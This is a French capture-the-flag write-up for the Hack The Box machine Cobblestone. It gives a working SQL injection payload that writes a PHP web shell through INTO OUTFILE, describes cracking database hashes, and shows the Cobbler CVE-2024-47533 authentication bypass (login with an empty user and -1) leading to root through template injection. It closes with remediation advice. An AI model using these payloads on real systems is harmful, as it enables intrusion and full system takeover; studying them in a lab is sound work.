---
id: "HTB-2026-COBBLESTONE"
title: "HTB Cobblestone : writeup Cobbler RCE (Insane Linux)"
seoTitle: "HTB Cobblestone : writeup Cobbler RCE"
seoDescription: "Writeup HTB Cobblestone (cobblestone.htb), Linux insane : SQLi de second ordre vers un web shell, SSH via la BDD, puis Cobbler CVE-2024-47533 en root."
excerpt: "Writeup HTB Cobblestone (cobblestone.htb), Linux insane : SQLi de second ordre vers un web shell, SSH via la BDD, puis Cobbler CVE-2024-47533 en root."
date: "2026-12-08"
updated: "2026-12-08"
retired: "2026-08-15"
tags: ["WRITEUP", "HACKTHEBOX", "LINUX", "INSANE", "SQLI", "COBBLER", "CVE-2024-47533"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "LINUX"
difficulty: "INSANE"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Parcours sur la machine

La chaîne retenue dans les notes de lab est **injection SQL de second ordre sur `vote.cobblestone.htb` → web shell PHP via `INTO OUTFILE` en `www-data` → credentials BDD → mot de passe `cobble` cassé → SSH → Cobbler XMLRPC en localhost → contournement d’auth CVE-2024-47533 et injection de template Cheetah → root**. D’autres solutions publiques obtiennent un shell web via XSS stocké et SSTI Twig ; c’est un autre point d’entrée, non utilisé ici.

`cobblestone.htb`, `vote.cobblestone.htb` et les noms associés sont les hôtes du lab. Mots de passe BDD, mots de passe cassés et flags sont des espaces réservés.

## Confirmer la surface d’attaque

```text
22/tcp open  ssh     OpenSSH 9.2p1 Debian
80/tcp open  http    Apache httpd 2.4.62
```

HTTP redirige vers `cobblestone.htb`. La source de l’index liste des noms frères dont `vote`, `deploy` et `mc`. Ajoutez-les au fichier hosts du poste avant d’interpréter un échec comme un bug applicatif.

`vote.cobblestone.htb` est la surface d’injection des notes. `deploy.cobblestone.htb` est une page d’équipe statique (utile pour des wordlists de noms, pas pour ce chemin).

## Pourquoi suggest/details écrit un fichier

Les suggestions `POST /suggest.php` stockent une `url` ensuite interpolée dans une requête quand `GET /details.php?id=N` rend la ligne. Une simple quote dans `url` produit un HTTP 500 sur details : injection SQL de second ordre classique. Les notes énumèrent cinq colonnes et confirment le privilège MySQL `FILE` avec un `secure_file_priv` vide, ce qui permet à `INTO OUTFILE` d’écrire là où l’utilisateur BDD peut créer des fichiers.

Écriture d’un web shell minimal dans la racine du vote :

```sql
' UNION SELECT 1,2,3,"<?php system($_GET['cmd']); ?>",5 INTO OUTFILE '/var/www/vote/shell.php'-- -
```

`http://vote.cobblestone.htb/shell.php?cmd=id` doit tourner sous l’utilisateur web. Les notes passent à un reverse shell et un PTY en `www-data`. Prouvez l’identité avec `id` avant de traiter les lectures suivantes comme cet utilisateur.

## Des credentials BDD à `cobble`

Depuis le web shell, lisez le connecteur BDD du site principal (notes : `/var/www/html/db/connection.php`). Il livre un utilisateur MySQL et un mot de passe pour la base `cobblestone`. Le dump de `users` renvoie des hashes SHA-256 pour `admin` et `cobble`. Le cassage hors ligne récupère `<COBBLE_PASSWORD>` pour `cobble`.

```bash
ssh cobble@cobblestone.htb
```

Les notes atterrissent en **rbash**. Traitez les terriers d’évasion comme optionnels ; la suite est la découverte de services locaux. `ss -ntlp` montre MariaDB sur 3306 et **l’API XMLRPC Cobbler sur `127.0.0.1:25151`**. Forward :

```bash
ssh cobble@cobblestone.htb -L 25151:127.0.0.1:25151
```

Un appel XMLRPC `version` renvoie **Cobbler 3.3.6**.

## Pourquoi le login Cobbler devient root

CVE-2024-47533 décrit un contournement d’authentification dans `login()` de Cobbler : un nom d’utilisateur vide avec le mot de passe `-1` renvoie un jeton administratif valide. Avec ce jeton, les notes écrivent un template Kickstart/autoinstall contenant un payload Cheetah qui appelle `os.system` pour un reverse shell, l’attachent à un profil, et déclenchent le rendu avec `generate_profile_autoinstall`. Cobbler tourne en root, donc les effets de bord du template rendu sont root.

Forme minimale de client (espaces réservés seulement) :

```python
import xmlrpc.client
s = xmlrpc.client.ServerProxy("http://127.0.0.1:25151")
t = s.login("", -1)  # CVE-2024-47533
# write_autoinstall_template + câblage de profil + generate_profile_autoinstall
```

Un listener reçoit un shell uid 0. Les notes enregistrent aussi le flag utilisateur sous `/home/john/user.txt` sur ce chemin ; n’inventez pas de pivot supplémentaire si un chemin lisible le livre déjà. Des writeups publics montrent d’autres abus Cobbler (credentials par défaut, autres sinks de template) ; une fois le chemin contournement + template opérationnel, ils sont inutiles.

## Remédiation et vérifications

Requêtes paramétrées sur chaque lecture des champs de suggestion stockés ; désactivez `FILE` pour le rôle BDD web et fixez un `secure_file_priv` non vide. Hashez les mots de passe avec un KDF lent, pas du SHA-256 brut. N’exposez pas Cobbler XMLRPC en localhost sans une authentification qui rejette le contournement `-1` ; mettez à jour au-delà des correctifs CVE-2024-47533 ; évitez de rendre du contenu Kickstart/Cheetah influencé par l’attaquant en root.

Un retest doit rejeter les payloads quote sans 500 ni outfile, refuser SSH avec l’ancien mot de passe cobble, et nier `login("", -1)` sur un Cobbler patché.

## Références

- Notes de lab : `rstride/htb` `box/linux/insane/cobblestone/`
- [0xdf — HTB: Cobblestone](https://0xdf.gitlab.io/2026/08/15/htb-cobblestone.html) (retraite le 15 août 2026 ; autre foothold XSS/Twig et détail Cobbler)
- CVE-2024-47533 (contournement d’authentification Cobbler)
